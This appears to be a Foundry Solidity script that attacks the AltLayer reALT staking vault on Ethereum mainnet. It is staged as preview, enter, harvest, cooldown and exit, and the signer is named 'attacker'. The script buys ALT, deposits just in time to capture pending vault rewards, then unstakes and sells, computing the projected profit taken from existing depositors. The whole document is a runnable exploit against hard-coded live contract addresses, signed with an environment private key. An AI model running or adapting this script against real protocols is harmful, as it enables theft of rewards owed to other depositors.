// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envUint(string calldata name) external view returns (uint256);
    function addr(uint256 privateKey) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20V {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IERC1155V {
    function balanceOf(address, uint256) external view returns (uint256);
    function setApprovalForAll(address, bool) external;
}
interface IStakedV {
    function stake(address to, address operator, uint256 amount) external;
    function cooldownToUnstake(address operator, uint256 amount) external;
    function unstake(address to, address operator, uint256 amount) external;
    function getAccruedRewards(uint16 distributionId, address staker, address operator) external view returns (uint256);
    function rewardBalance(uint16 distributionId, address operator, address staker) external view returns (uint256);
    function distributions(uint16) external view returns (uint128 emissionPerSecond, address rewardToken, address rewardVault, uint40 startTime, uint40 endTime, uint256 index, uint40 updateTimestamp);
    function totalVotingStake() external view returns (uint256);
    function votingStake(address staker, address operator) external view returns (uint256);
    function cooldownSeconds() external view returns (uint40);
    function cooldowns(address user, address operator) external view returns (uint40 timestamp, uint216 amount);
}
interface IERC4626V {
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function deposit(uint256 assets, address receiver) external returns (uint256 shares);
    function redeem(uint256 shares, address receiver, address owner) external returns (uint256 assets);
    function claim(uint16 distributionId) external;
    function stake() external;
}
interface IUniV2RouterV {
    function getAmountsOut(uint amountIn, address[] calldata path) external view returns (uint[] memory);
    function swapExactETHForTokens(uint amountOutMin, address[] calldata path, address to, uint deadline) external payable returns (uint[] memory);
    function swapExactTokensForETH(uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline) external returns (uint[] memory);
}

/// @notice AltLayer reALT vault JIT reward capture + emission stream execution package.
/// STAGE=preview (read-only) | enter (buy ALT, stake, deposit, harvest initial pending) |
/// harvest (permissionless vault.claim+stake) | cooldown (harvest, redeem shares, start 21d cooldown) |
/// exit (after 21d: unstake to ALT, sell ALT -> ETH).
contract AltLayerJitScript {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);

    address constant ALT = 0x8457CA5040ad67fdebbCC8EdCE889A335Bc0fbFB;
    address constant STAKED = 0xb6D149C8DdA37aAAa2F8AD0934f2e5682C35890B;
    address constant REALT = 0xF96798F49936EfB1a56F99Ceae924b6B8359afFb;
    address constant OPERATOR = 0x639067741509cD8705be8FCe130C0B31Daa62837;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    uint256 constant OP_ID = uint256(uint160(OPERATOR));

    function _pending() internal view returns (uint256) {
        return IStakedV(STAKED).getAccruedRewards(1, REALT, OPERATOR) + IStakedV(STAKED).rewardBalance(1, OPERATOR, REALT);
    }
    function _ethUsd() internal view returns (uint256) {
        // Uniswap V2 WETH/USDT reserves (token0 WETH 18dp, token1 USDT 6dp)
        (uint112 r0, uint112 r1,) = IUniV2PairLike(0x0d4a11d5EEaaC28EC3F61d100daF4d40471f1852).getReserves();
        return (uint256(r1) * 1e12) / uint256(r0); // USDT per ETH scaled 1e6? returns ~1541
    }
    function _quoteAltOut(uint256 ethIn) internal view returns (uint256) {
        address[] memory path = new address[](3);
        path[0] = WETH; path[1] = USDT; path[2] = ALT;
        uint[] memory outs = IUniV2RouterV(ROUTER).getAmountsOut(ethIn, path);
        return outs[2];
    }
    function preview() internal {
        uint256 ethIn = vm.envOr("ETH_IN_WEI", uint256(324000000000000000));
        uint256 waitDays = vm.envOr("WAIT_DAYS", uint256(90));
        uint256 pending = _pending();
        uint256 A = IERC4626V(REALT).totalAssets();
        uint256 S = IERC4626V(REALT).totalSupply();
        uint256 altOut = _quoteAltOut(ethIn);
        (uint128 emission,,,uint40 startTime,uint40 endTime,uint256 index,uint40 upd) = IStakedV(STAKED).distributions(1);
        uint256 vaultVoting = IStakedV(STAKED).votingStake(REALT, OPERATOR);
        uint256 totalVoting = IStakedV(STAKED).totalVotingStake();
        uint256 pendingAtT = pending + (uint256(emission) * waitDays * 1 days * vaultVoting) / totalVoting;
        uint256 projectedProfit = (altOut * pendingAtT) / (A + altOut);
        emit log_named_uint("chainid", block.chainid);
        emit log_named_uint("block", block.number);
        emit log_named_uint("timestamp", block.timestamp);
        emit log_named_uint("pending_ALT", pending);
        emit log_named_uint("vault_totalAssets_stALT", A);
        emit log_named_uint("vault_totalSupply_reALT", S);
        emit log_named_uint("vault_votingStake", vaultVoting);
        emit log_named_uint("totalVotingStake", totalVoting);
        emit log_named_uint("cooldownSeconds", IStakedV(STAKED).cooldownSeconds());
        emit log_named_uint("emissionPerSecond", uint256(emission));
        emit log_named_uint("distributionEndTime", uint256(endTime));
        emit log_named_uint("distributionUpdateTimestamp", uint256(upd));
        emit log_named_uint("distributionIndex", index);
        emit log_named_uint("eth_in_wei", ethIn);
        emit log_named_uint("alt_out_for_eth_in", altOut);
        emit log_named_uint("wait_days", waitDays);
        emit log_named_uint("projected_pending_at_T_ALT", pendingAtT);
        emit log_named_uint("projected_jit_profit_stALT", projectedProfit);
        emit log_named_uint("ethUsd_from_v2", _ethUsd());
    }

    function enter(address attacker, uint256 ethIn) internal {
        address[] memory buyPath = new address[](3);
        buyPath[0] = WETH; buyPath[1] = USDT; buyPath[2] = ALT;
        IUniV2RouterV(ROUTER).swapExactETHForTokens{value: ethIn}(0, buyPath, attacker, block.timestamp);
        uint256 altBal = IERC20V(ALT).balanceOf(attacker);
        // The script executes as `attacker` inside broadcast; approvals and calls are from attacker.
        IERC20V(ALT).approve(STAKED, altBal);
        IStakedV(STAKED).stake(attacker, OPERATOR, altBal);
        IERC1155V(STAKED).setApprovalForAll(REALT, true);
        uint256 shares = IERC4626V(REALT).deposit(altBal, attacker);
        IERC4626V(REALT).claim(1);
        IERC4626V(REALT).stake();
        emit log_named_uint("enter_alt_in", altBal);
        emit log_named_uint("enter_shares_reALT", shares);
    }

    function run() external {
        string memory stage = vm.envOr("STAGE", string("preview"));
        if (keccak256(bytes(stage)) == keccak256(bytes("preview"))) {
            preview();
            return;
        }
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        if (keccak256(bytes(stage)) == keccak256(bytes("enter"))) {
            uint256 ethIn = vm.envOr("ETH_IN_WEI", uint256(324000000000000000));
            vm.startBroadcast(pk);
            enter(attacker, ethIn);
            vm.stopBroadcast();
            return;
        }
        if (keccak256(bytes(stage)) == keccak256(bytes("harvest"))) {
            vm.startBroadcast(pk);
            IERC4626V(REALT).claim(1);
            IERC4626V(REALT).stake();
            vm.stopBroadcast();
            return;
        }
        if (keccak256(bytes(stage)) == keccak256(bytes("cooldown"))) {
            uint256 shares = IERC4626V(REALT).balanceOf(attacker);
            require(shares > 0, "no reALT shares");
            vm.startBroadcast(pk);
            IERC4626V(REALT).claim(1);
            IERC4626V(REALT).stake();
            uint256 assetsOut = IERC4626V(REALT).redeem(shares, attacker, attacker);
            IStakedV(STAKED).cooldownToUnstake(OPERATOR, assetsOut);
            vm.stopBroadcast();
            emit log_named_uint("cooldown_stALT", assetsOut);
            return;
        }
        require(keccak256(bytes(stage)) == keccak256(bytes("exit")), "STAGE preview|enter|harvest|cooldown|exit");
        (uint40 cdTs, uint216 cdAmt) = IStakedV(STAKED).cooldowns(attacker, OPERATOR);
        require(cdAmt > 0, "no cooldown");
        require(block.timestamp >= uint256(cdTs) + uint256(IStakedV(STAKED).cooldownSeconds()), "cooldown not finished");
        uint256 balBefore = attacker.balance;
        vm.startBroadcast(pk);
        IStakedV(STAKED).unstake(attacker, OPERATOR, uint256(cdAmt));
        uint256 altBal = IERC20V(ALT).balanceOf(attacker);
        IERC20V(ALT).approve(ROUTER, altBal);
        address[] memory sellPath = new address[](3);
        sellPath[0] = ALT; sellPath[1] = USDT; sellPath[2] = WETH;
        IUniV2RouterV(ROUTER).swapExactTokensForETH(altBal, 0, sellPath, attacker, block.timestamp);
        vm.stopBroadcast();
        emit log_named_uint("exit_stALT_unstaked", uint256(cdAmt));
        emit log_named_uint("exit_ALT_sold", altBal);
        emit log_named_int("exit_eth_delta", int256(attacker.balance) - int256(balBefore));
    }
}
interface IUniV2PairLike {
    function getReserves() external view returns (uint112, uint112, uint32);
}
